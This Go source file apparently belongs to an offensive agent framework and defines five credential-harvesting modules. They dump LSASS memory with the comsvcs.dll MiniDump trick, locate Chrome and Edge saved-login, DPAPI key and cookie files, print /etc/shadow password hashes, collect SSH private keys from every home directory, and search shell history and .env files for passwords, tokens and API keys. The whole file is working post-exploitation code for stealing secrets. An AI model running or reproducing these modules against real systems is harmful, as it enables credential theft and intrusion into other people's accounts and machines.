package creds

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"

	"holoflux/core"
)

func init() {
	core.Register(&WinLSASS{})
	core.Register(&WinDPAPI{})
	core.Register(&LinShadow{})
	core.Register(&LinSSHKeys{})
	core.Register(&LinHistory{})
}

// ── WinLSASS — LSASS memory dump via comsvcs.dll MiniDump ───────────────────
type WinLSASS struct {
	ctx      *core.AgentContext
	dumpPath string
}

func (w *WinLSASS) Name() string             { return "win_lsass" }
func (w *WinLSASS) Category() string          { return "creds" }
func (w *WinLSASS) Tags() []string            { return []string{"creds", "windows", "admin", "intrusive", "high-risk"} }
func (w *WinLSASS) Platform() []string        { return []string{"windows"} }
func (w *WinLSASS) RequiresPrivilege() string { return "admin" }
func (w *WinLSASS) RiskLevel() int            { return 4 }
func (w *WinLSASS) Dependencies() []string    { return nil }
func (w *WinLSASS) Options() []core.Option {
	return []core.Option{
		{Name: "OUTPUT", Type: "path", Required: true, Description: "dump file output path"},
		{Name: "METHOD", Type: "string", Default: "comsvcs", Description: "dump method: comsvcs"},
	}
}
func (w *WinLSASS) Init(ctx *core.AgentContext) error {
	w.ctx = ctx
	if !ctx.IsAdmin {
		return fmt.Errorf("win_lsass: admin privileges required")
	}
	return nil
}
func (w *WinLSASS) Execute(args map[string]string) (core.Result, error) {
	output := args["OUTPUT"]
	if output == "" {
		return core.Result{Error: "OUTPUT path is required"}, nil
	}
	w.dumpPath = output
	cmd := exec.Command("tasklist", "/FI", "IMAGENAME eq lsass.exe", "/FO", "CSV", "/NH")
	out, err := cmd.Output()
	if err != nil {
		return core.Result{Error: fmt.Sprintf("tasklist failed: %v", err)}, nil
	}
	pid, err := parseLsassPID(string(out))
	if err != nil {
		return core.Result{Error: fmt.Sprintf("lsass PID: %v", err)}, nil
	}
	method := args["METHOD"]
	if method == "" {
		method = "comsvcs"
	}
	if method != "comsvcs" {
		return core.Result{Error: fmt.Sprintf("unsupported method: %s", method)}, nil
	}
	dumpCmd := exec.Command("rundll32.exe", "comsvcs.dll,", "MiniDump", strconv.Itoa(pid), output, "full")
	if dumpOut, err := dumpCmd.CombinedOutput(); err != nil {
		return core.Result{Error: fmt.Sprintf("MiniDump failed: %v — %s", err, string(dumpOut))}, nil
	}
	info, err := os.Stat(output)
	if err != nil {
		return core.Result{Error: fmt.Sprintf("dump not created: %v", err)}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("LSASS dump: %s (%d bytes, PID %d)", output, info.Size(), pid)}, nil
}
func (w *WinLSASS) Cleanup() error {
	if w.dumpPath != "" {
		os.Remove(w.dumpPath)
	}
	return nil
}
func parseLsassPID(csv string) (int, error) {
	for _, line := range strings.Split(strings.TrimSpace(csv), "\n") {
		fields := strings.Split(strings.TrimSpace(line), ",")
		if len(fields) >= 2 {
			if pid, err := strconv.Atoi(strings.Trim(fields[1], "\" ")); err == nil && pid > 0 {
				return pid, nil
			}
		}
	}
	return 0, fmt.Errorf("lsass.exe not found")
}

// ── WinDPAPI — Browser credential file discovery (Chrome / Edge) ────────────
type WinDPAPI struct{ ctx *core.AgentContext }

func (w *WinDPAPI) Name() string             { return "win_dpapi" }
func (w *WinDPAPI) Category() string          { return "creds" }
func (w *WinDPAPI) Tags() []string            { return []string{"creds", "windows", "browsers"} }
func (w *WinDPAPI) Platform() []string        { return []string{"windows"} }
func (w *WinDPAPI) RequiresPrivilege() string { return "none" }
func (w *WinDPAPI) RiskLevel() int            { return 3 }
func (w *WinDPAPI) Dependencies() []string    { return nil }
func (w *WinDPAPI) Options() []core.Option {
	return []core.Option{{Name: "BROWSER", Type: "string", Default: "all", Description: "chrome, edge, or all"}}
}
func (w *WinDPAPI) Init(ctx *core.AgentContext) error { w.ctx = ctx; return nil }
func (w *WinDPAPI) Cleanup() error                    { return nil }
func (w *WinDPAPI) Execute(args map[string]string) (core.Result, error) {
	browser := strings.ToLower(args["BROWSER"])
	if browser == "" {
		browser = "all"
	}
	localAppData := os.Getenv("LOCALAPPDATA")
	if localAppData == "" {
		return core.Result{Error: "LOCALAPPDATA not set"}, nil
	}
	type bDef struct{ name, base string }
	browsers := []bDef{
		{"chrome", filepath.Join(localAppData, "Google", "Chrome", "User Data")},
		{"edge", filepath.Join(localAppData, "Microsoft", "Edge", "User Data")},
	}
	var results []string
	for _, b := range browsers {
		if browser != "all" && browser != b.name {
			continue
		}
		matches, _ := filepath.Glob(filepath.Join(b.base, "*", "Login Data"))
		if info, err := os.Stat(filepath.Join(b.base, "Login Data")); err == nil && !info.IsDir() {
			matches = append(matches, filepath.Join(b.base, "Login Data"))
		}
		for _, m := range matches {
			if info, err := os.Stat(m); err == nil {
				results = append(results, fmt.Sprintf("[%s] %s (%d bytes)", b.name, m, info.Size()))
			}
		}
		if info, err := os.Stat(filepath.Join(b.base, "Local State")); err == nil {
			results = append(results, fmt.Sprintf("[%s] DPAPI key: %s (%d bytes)", b.name, filepath.Join(b.base, "Local State"), info.Size()))
		}
		cookieMatches, _ := filepath.Glob(filepath.Join(b.base, "*", "Network", "Cookies"))
		for _, m := range cookieMatches {
			if info, err := os.Stat(m); err == nil {
				results = append(results, fmt.Sprintf("[%s] Cookies: %s (%d bytes)", b.name, m, info.Size()))
			}
		}
	}
	if len(results) == 0 {
		return core.Result{Success: true, Output: "no browser credential files found"}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("found %d credential locations:\n%s", len(results), strings.Join(results, "\n"))}, nil
}

// ── LinShadow — /etc/shadow reader ──────────────────────────────────────────
type LinShadow struct{ ctx *core.AgentContext }

func (l *LinShadow) Name() string             { return "lin_shadow" }
func (l *LinShadow) Category() string          { return "creds" }
func (l *LinShadow) Tags() []string            { return []string{"creds", "linux", "admin"} }
func (l *LinShadow) Platform() []string        { return []string{"linux"} }
func (l *LinShadow) RequiresPrivilege() string { return "root" }
func (l *LinShadow) RiskLevel() int            { return 4 }
func (l *LinShadow) Dependencies() []string    { return nil }
func (l *LinShadow) Options() []core.Option {
	return []core.Option{{Name: "FILTER", Type: "string", Description: "filter by username"}}
}
func (l *LinShadow) Cleanup() error { return nil }
func (l *LinShadow) Init(ctx *core.AgentContext) error {
	l.ctx = ctx
	if ctx.User != "root" && !ctx.IsAdmin {
		return fmt.Errorf("lin_shadow: root privileges required")
	}
	return nil
}
func (l *LinShadow) Execute(args map[string]string) (core.Result, error) {
	data, err := os.ReadFile("/etc/shadow")
	if err != nil {
		if out, err2 := exec.Command("cat", "/etc/shadow").Output(); err2 != nil {
			return core.Result{Error: fmt.Sprintf("read /etc/shadow: %v (cat: %v)", err, err2)}, nil
		} else {
			data = out
		}
	}
	filter := args["FILTER"]
	var entries []string
	for _, line := range strings.Split(strings.TrimSpace(string(data)), "\n") {
		if line == "" {
			continue
		}
		parts := strings.SplitN(line, ":", 3)
		if len(parts) < 2 {
			continue
		}
		username, hashField := parts[0], parts[1]
		if filter != "" && !strings.Contains(strings.ToLower(username), strings.ToLower(filter)) {
			continue
		}
		status := "locked"
		if hashField != "" && hashField != "*" && hashField != "!" && hashField != "!!" {
			status = "has_hash"
		}
		entries = append(entries, fmt.Sprintf("%s [%s]: %s", username, status, line))
	}
	if len(entries) == 0 {
		return core.Result{Success: true, Output: "no matching shadow entries"}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("%d shadow entries:\n%s", len(entries), strings.Join(entries, "\n"))}, nil
}

// ── LinSSHKeys — SSH private key collector ──────────────────────────────────
type LinSSHKeys struct{ ctx *core.AgentContext }

func (l *LinSSHKeys) Name() string             { return "lin_sshkeys" }
func (l *LinSSHKeys) Category() string          { return "creds" }
func (l *LinSSHKeys) Tags() []string            { return []string{"creds", "linux", "ssh", "safe"} }
func (l *LinSSHKeys) Platform() []string        { return []string{"linux"} }
func (l *LinSSHKeys) RequiresPrivilege() string { return "none" }
func (l *LinSSHKeys) RiskLevel() int            { return 3 }
func (l *LinSSHKeys) Dependencies() []string    { return nil }
func (l *LinSSHKeys) Options() []core.Option {
	return []core.Option{{Name: "COLLECT", Type: "bool", Default: false, Description: "read private key contents"}}
}
func (l *LinSSHKeys) Init(ctx *core.AgentContext) error { l.ctx = ctx; return nil }
func (l *LinSSHKeys) Cleanup() error                    { return nil }
func (l *LinSSHKeys) Execute(args map[string]string) (core.Result, error) {
	collect := strings.EqualFold(args["COLLECT"], "true")
	var dirs []string
	if home, err := os.UserHomeDir(); err == nil {
		dirs = append(dirs, filepath.Join(home, ".ssh"))
	}
	dirs = append(dirs, "/root/.ssh")
	if entries, err := os.ReadDir("/home"); err == nil {
		for _, e := range entries {
			if e.IsDir() {
				dirs = append(dirs, filepath.Join("/home", e.Name(), ".ssh"))
			}
		}
	}
	keyNames := []string{"id_rsa", "id_ed25519", "id_ecdsa", "id_dsa", "id_xmss"}
	seen := make(map[string]bool)
	var results []string
	for _, dir := range dirs {
		for _, kn := range keyNames {
			kp := filepath.Join(dir, kn)
			if seen[kp] {
				continue
			}
			seen[kp] = true
			info, err := os.Stat(kp)
			if err != nil {
				continue
			}
			kt := classifyKey(kn)
			entry := fmt.Sprintf("[%s] %s (perms=%o, size=%d)", kt, kp, info.Mode().Perm(), info.Size())
			if collect {
				if content, err := os.ReadFile(kp); err != nil {
					entry += fmt.Sprintf(" [read error: %v]", err)
				} else {
					entry += fmt.Sprintf("\n--- BEGIN KEY ---\n%s--- END KEY ---", string(content))
				}
			}
			results = append(results, entry)
		}
	}
	if len(results) == 0 {
		return core.Result{Success: true, Output: "no SSH private keys found"}, nil
	}
	return core.Result{Success: true, Output: fmt.Sprintf("found %d SSH keys:\n%s", len(results), strings.Join(results, "\n"))}, nil
}

func classifyKey(name string) string {
	for _, kv := range [][2]string{{"rsa", "RSA"}, {"ed25519", "ED25519"}, {"ecdsa", "ECDSA"}, {"dsa", "DSA"}, {"xmss", "XMSS"}} {
		if strings.Contains(name, kv[0]) {
			return kv[1]
		}
	}
	return "UNKNOWN"
}

// ── LinHistory — Shell history + .env credential scanner ────────────────────
type LinHistory struct{ ctx *core.AgentContext }

func (l *LinHistory) Name() string             { return "lin_history" }
func (l *LinHistory) Category() string          { return "creds" }
func (l *LinHistory) Tags() []string            { return []string{"creds", "linux", "safe"} }
func (l *LinHistory) Platform() []string        { return []string{"linux"} }
func (l *LinHistory) RequiresPrivilege() string { return "none" }
func (l *LinHistory) RiskLevel() int            { return 2 }
func (l *LinHistory) Dependencies() []string    { return nil }
func (l *LinHistory) Options() []core.Option {
	return []core.Option{
		{Name: "MAX_LINES", Type: "string", Default: "1000", Description: "max history lines to scan"},
		{Name: "PATTERNS", Type: "string", Default: "password,token,key,secret,api_key", Description: "credential patterns (comma-sep)"},
	}
}
func (l *LinHistory) Init(ctx *core.AgentContext) error { l.ctx = ctx; return nil }
func (l *LinHistory) Cleanup() error                    { return nil }
func (l *LinHistory) Execute(args map[string]string) (core.Result, error) {
	maxLines := 1000
	if v := args["MAX_LINES"]; v != "" {
		if n, err := strconv.Atoi(v); err == nil {
			maxLines = n
		}
	}
	patternStr := args["PATTERNS"]
	if patternStr == "" {
		patternStr = "password,token,key,secret,api_key"
	}
	patterns := strings.Split(strings.ToLower(patternStr), ",")
	for i := range patterns {
		patterns[i] = strings.TrimSpace(patterns[i])
	}
	home, err := os.UserHomeDir()
	if err != nil {
		return core.Result{Error: fmt.Sprintf("cannot determine home: %v", err)}, nil
	}
	var results []string
	for _, hf := range []string{
		filepath.Join(home, ".bash_history"),
		filepath.Join(home, ".zsh_history"),
		filepath.Join(home, ".sh_history"),
	} {
		data, err := os.ReadFile(hf)
		if err != nil {
			continue
		}
		lines := strings.Split(string(data), "\n")
		start := 0
		if len(lines) > maxLines {
			start = len(lines) - maxLines
		}
		var matches []string
		for i := start; i < len(lines); i++ {
			lower := strings.ToLower(lines[i])
			for _, pat := range patterns {
				if strings.Contains(lower, pat) {
					matches = append(matches, fmt.Sprintf("  L%d: %s", i+1, strings.TrimSpace(lines[i])))
					break
				}
			}
		}
		if len(matches) > 0 {
			results = append(results, fmt.Sprintf("[history] %s (%d hits):", hf, len(matches)))
			results = append(results, matches...)
		}
	}
	for _, ef := range findEnvFiles(home, 3) {
		data, err := os.ReadFile(ef)
		if err != nil {
			continue
		}
		var matches []string
		for i, line := range strings.Split(string(data), "\n") {
			line = strings.TrimSpace(line)
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			for _, pat := range patterns {
				if strings.Contains(strings.ToLower(line), pat) {
					matches = append(matches, fmt.Sprintf("  L%d: %s", i+1, line))
					break
				}
			}
		}
		if len(matches) > 0 {
			results = append(results, fmt.Sprintf("[env] %s (%d hits):", ef, len(matches)))
			results = append(results, matches...)
		}
	}
	if len(results) == 0 {
		return core.Result{Success: true, Output: "no credential patterns found"}, nil
	}
	return core.Result{Success: true, Output: strings.Join(results, "\n")}, nil
}

func findEnvFiles(root string, maxDepth int) []string {
	var out []string
	walkEnv(root, 0, maxDepth, &out)
	return out
}

func walkEnv(dir string, depth, maxDepth int, out *[]string) {
	if depth > maxDepth {
		return
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		return
	}
	for _, e := range entries {
		name := e.Name()
		if e.IsDir() {
			if strings.HasPrefix(name, ".") || name == "node_modules" || name == "vendor" || name == "__pycache__" {
				continue
			}
			walkEnv(filepath.Join(dir, name), depth+1, maxDepth, out)
		} else if name == ".env" || strings.HasPrefix(name, ".env.") {
			*out = append(*out, filepath.Join(dir, name))
		}
	}
}
